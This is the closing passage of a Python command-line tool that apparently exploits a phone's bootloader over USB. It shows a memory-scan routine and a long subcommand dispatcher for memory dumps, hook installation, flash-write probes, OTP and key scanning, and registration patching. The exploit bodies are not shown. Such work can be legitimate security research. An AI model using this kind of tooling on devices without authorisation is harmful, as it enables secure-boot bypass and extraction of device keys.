        value = struct.unpack("<Q", frame)[0]
        if value >> 32 == 0x66 and value & 0xFFFFFFFF == 0:
            continue
        if value == 0xFFFFFFFFFFFFFFFF:
            print("[scan] end marker - all patterns scanned")
            return 0
        tag = value >> 32
        addr = value & 0xFFFFFFFF
        name = labels[tag - 1] if 0 < tag <= len(labels) else f"tag {tag}"
        print(f"[scan] hit {name}: {addr:#x}", flush=True)
    print("[scan] no end marker")
    return 1


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--trace", action="store_true")
    ap.add_argument("--port", help="serial port of the phone (e.g. COM4); "
                                  "defaults to direct libusb")
    sub = ap.add_subparsers(dest="cmd", required=True)
    sub.add_parser("pit")
    sub.add_parser("marker")
    sub.add_parser("proof")
    sub.add_parser("dump-param")
    sub.add_parser("dump-param8")
    sub.add_parser("demo")
    sub.add_parser("otp-scan")
    sub.add_parser("blk-write")
    sub.add_parser("blk-read")
    sub.add_parser("mmu-read")
    dump = sub.add_parser("mmu-dump")
    dump.add_argument("--resume", action="store_true")
    sub.add_parser("mmu-signal")
    sub.add_parser("mmu-signal-unmasked")
    dumpw = sub.add_parser("dump")
    dumpw.add_argument("addr", type=lambda v: int(v, 0))
    dumpw.add_argument("length", type=lambda v: int(v, 0))
    for name in ("dump-arm", "dump-trigger"):
        dw = sub.add_parser(name)
        dw.add_argument("addr", type=lambda v: int(v, 0))
        dw.add_argument("length", type=lambda v: int(v, 0))
    sub.add_parser("prime")
    sub.add_parser("install-hook")
    smp = sub.add_parser("smp-hook")
    smp.add_argument("--resume", action="store_true",
                     help="attach to a live session without ODIN/LOKE")
    sub.add_parser("text-blk-probe")
    wtp = sub.add_parser("text-write-probe")
    wtp.add_argument("--part", default="fmp_selftest",
                     help="disposable PIT partition (default fmp_selftest)")
    wtp.add_argument("--resume", action="store_true",
                     help="attach to a live LOKE session without handshake")
    ft = sub.add_parser("text-flash-test")
    ft.add_argument("--part", default="fmp_selftest",
                    help="disposable 1-block PIT partition (default fmp_selftest)")
    ft.add_argument("--resume", action="store_true",
                    help="attach to a live LOKE session without handshake")
    smpt = sub.add_parser("smp-text-hook")
    smpt.add_argument("--resume", action="store_true",
                      help="attach to a live LOKE session without handshake")
    dp = sub.add_parser("text-dev-probe")
    dp.add_argument("--resume", action="store_true",
                    help="attach to a live LOKE session without handshake")
    ident = sub.add_parser("live-identity")
    ident.add_argument("--resume", action="store_true",
                       help="attach to a live LOKE session without handshake")
    ident.add_argument("--expect", default="A356EXXUBEZJ2",
                       help="expected LK build version")
    otpf = sub.add_parser("otp-fingerprint")
    otpf.add_argument("--resume", action="store_true",
                      help="attach to a live LOKE session without handshake")
    key2p = sub.add_parser("otp-key2-probe")
    key2p.add_argument("--resume", action="store_true",
                       help="attach to a live LOKE session without handshake")
    key2c = sub.add_parser("otp-key2-check")
    key2c.add_argument("--keys", type=Path, default=Path("keys-test"),
                       help="keys dir containing hmac.bin + st1.pem")
    sweep = sub.add_parser("otp-read-sweep")
    sweep.add_argument("--resume", action="store_true",
                       help="attach to a live LOKE session without handshake")
    sub.add_parser("unlock-state")
    sub.add_parser("bl0-info")
    sub.add_parser("mem-probe")
    sip = sub.add_parser("sip-key-probe")
    sip.add_argument("--sel", type=lambda v: int(v, 0), default=7,
                     help="w1 selector (default 7 from harx.bin @0x34d0)")
    sip.add_argument("--smc", type=lambda v: int(v, 0), default=0xC200101D)
    sub.add_parser("slot-names")
    sub.add_parser("patch-registration")
    otp_state = sub.add_parser("otp-state")
    otp_state.add_argument("--resume", action="store_true")
    scan = sub.add_parser("scan-key")
    scan.add_argument("--values",
                      help="comma separated hex patterns (default: ST2 key)")
    scan.add_argument("--mask32", action="store_true",
                      help="compare only the low 32 bits (PAC-signed pointers)")
    sub.add_parser("scan-trigger")
    read = sub.add_parser("read")
    read.add_argument("addr", type=lambda v: int(v, 0))
    read.add_argument("length", type=lambda v: int(v, 0))
    read.add_argument("--compare", type=Path,
                      help="sboot.bin to verify the read against")
    args = ap.parse_args()
    try:
        if args.cmd == "pit":
            return action_pit(args.port, args.trace)
        if args.cmd == "proof":
            return action_proof(args.port, args.trace)
        if args.cmd == "dump-param":
            return action_dump_param(args.port, args.trace)
        if args.cmd == "dump-param8":
            return action_dump_param8(args.port, args.trace)
        if args.cmd == "demo":
            return action_demo(args.port, args.trace)
        if args.cmd == "otp-scan":
            return action_otp_scan(args.port, args.trace)
        if args.cmd == "blk-write":
            return action_blk_write(args.port, args.trace)
        if args.cmd == "blk-read":
            return action_blk_read(args.port, args.trace)
        if args.cmd == "mmu-read":
            return action_mmu_read(args.port, args.trace)
        if args.cmd == "mmu-dump":
            return action_mmu_dump(args.port, args.trace, args.resume)
        if args.cmd == "mmu-signal":
            return action_mmu_signal(args.port, args.trace)
        if args.cmd == "mmu-signal-unmasked":
            return action_mmu_signal(args.port, args.trace, unmasked=True)
        if args.cmd == "dump":
            return action_dump(args.port, args.addr, args.length, args.trace)
        if args.cmd == "dump-arm":
            return action_dump_arm(args.port, args.addr, args.length, args.trace)
        if args.cmd == "dump-trigger":
            return action_dump_trigger(args.port, args.addr, args.length,
                                       args.trace)
        if args.cmd == "prime":
            return action_prime(args.port, args.trace)
        if args.cmd == "install-hook":
            return action_install_hook(args.port, args.trace)
        if args.cmd == "smp-hook":
            return action_smp_hook(args.port, args.trace, args.resume)
        if args.cmd == "text-blk-probe":
            return action_text_blk_probe(args.port, args.trace)
        if args.cmd == "text-write-probe":
            return action_text_write_probe(args.port, args.trace,
                                           args.part.encode(), args.resume)
        if args.cmd == "text-flash-test":
            return action_text_flash_test(args.port, args.trace,
                                          args.part.encode(), args.resume)
        if args.cmd == "smp-text-hook":
            return action_smp_text_hook(args.port, args.trace, args.resume)
        if args.cmd == "text-dev-probe":
            return action_text_dev_probe(args.port, args.trace, args.resume)
        if args.cmd == "live-identity":
            return action_live_identity(args.port, args.trace, args.resume,
                                        args.expect)
        if args.cmd == "otp-fingerprint":
            return action_otp_fingerprint(args.port, args.trace, args.resume)
        if args.cmd == "otp-key2-probe":
            return action_otp_key2_probe(args.port, args.trace, args.resume)
        if args.cmd == "otp-key2-check":
            return action_otp_key2_check(args.port, args.keys, args.trace)
        if args.cmd == "otp-read-sweep":
            return action_otp_read_sweep(args.port, args.trace, args.resume)
        if args.cmd == "unlock-state":
            return action_unlock_state(args.port, args.trace)
        if args.cmd == "bl0-info":
            return action_bl0_info(args.port, args.trace)
        if args.cmd == "mem-probe":
            return action_mem_probe(args.port, args.trace)
        if args.cmd == "sip-key-probe":
            return action_sip_key_probe(args.port, args.sel, args.smc,
                                        args.trace)
        if args.cmd == "slot-names":
            return action_slot_names(args.port, args.trace)
        if args.cmd == "patch-registration":
            return action_patch_registration(args.port, args.trace)
        if args.cmd == "otp-state":
            return action_otp_state(args.port, args.trace, args.resume)
        if args.cmd == "scan-key":
            return action_scan_key(args.port, args.trace, args.values,
                                   args.mask32)
        if args.cmd == "scan-trigger":
            return action_scan_trigger(args.port, args.trace)
        if args.cmd == "marker":
            return action_marker(args.port, args.trace)
        return action_read(args.port, args.addr, args.length, args.compare,
                           args.trace)
    except (usb.core.USBError, RuntimeError) as exc:
        print(f"error: {exc}")
        return 1


if __name__ == "__main__":
    sys.exit(main())
